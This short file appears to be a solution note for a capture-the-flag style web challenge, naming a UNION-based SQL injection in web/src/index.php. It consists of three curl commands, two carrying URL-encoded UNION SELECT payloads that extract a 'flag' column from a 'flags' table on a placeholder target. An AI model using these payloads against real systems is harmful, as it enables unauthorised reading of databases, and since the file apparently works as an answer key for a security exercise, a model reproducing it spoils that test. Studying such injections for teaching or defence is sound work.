<!-- Vulnerability Type: UNION-based SQL Injection | Sink: web/src/index.php:13 -->

## Quick Commands
```bash
curl "http://TARGET_URL/index.php?search=a"
curl "http://TARGET_URL/index.php?search=a%27%20UNION%20SELECT%201,flag,3%20FROM%20flags--%20-"
curl "http://TARGET_URL/index.php?search=%25%27%20UNION%20SELECT%2099,flag,99%20FROM%20flags--%20-"
```